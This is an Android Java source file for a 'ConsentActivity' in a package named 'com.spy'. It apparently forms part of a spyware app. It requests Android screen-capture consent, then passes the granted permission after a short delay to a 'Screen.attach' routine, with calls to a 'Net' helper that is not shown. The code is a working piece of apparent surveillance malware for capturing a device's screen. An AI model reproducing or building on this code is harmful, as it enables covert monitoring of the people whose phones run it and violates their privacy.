package com.spy;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;

public class ConsentActivity extends Activity {

    private static final int REQ = 1001;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        Net.promoteProjection();
        try {
            startActivityForResult(Screen.consent(this), REQ);
        } catch (Exception e) {
            finish();
        }
    }

    @Override protected void onActivityResult(int req, int res, Intent data) {
        if (req == REQ && res == RESULT_OK && data != null) {
            Net.promoteProjection();
            final Intent d = data;
            new Handler(Looper.getMainLooper()).postDelayed(
                    () -> Screen.attach(getApplicationContext(), REQ, d), 600);
        }
        finish();
    }
}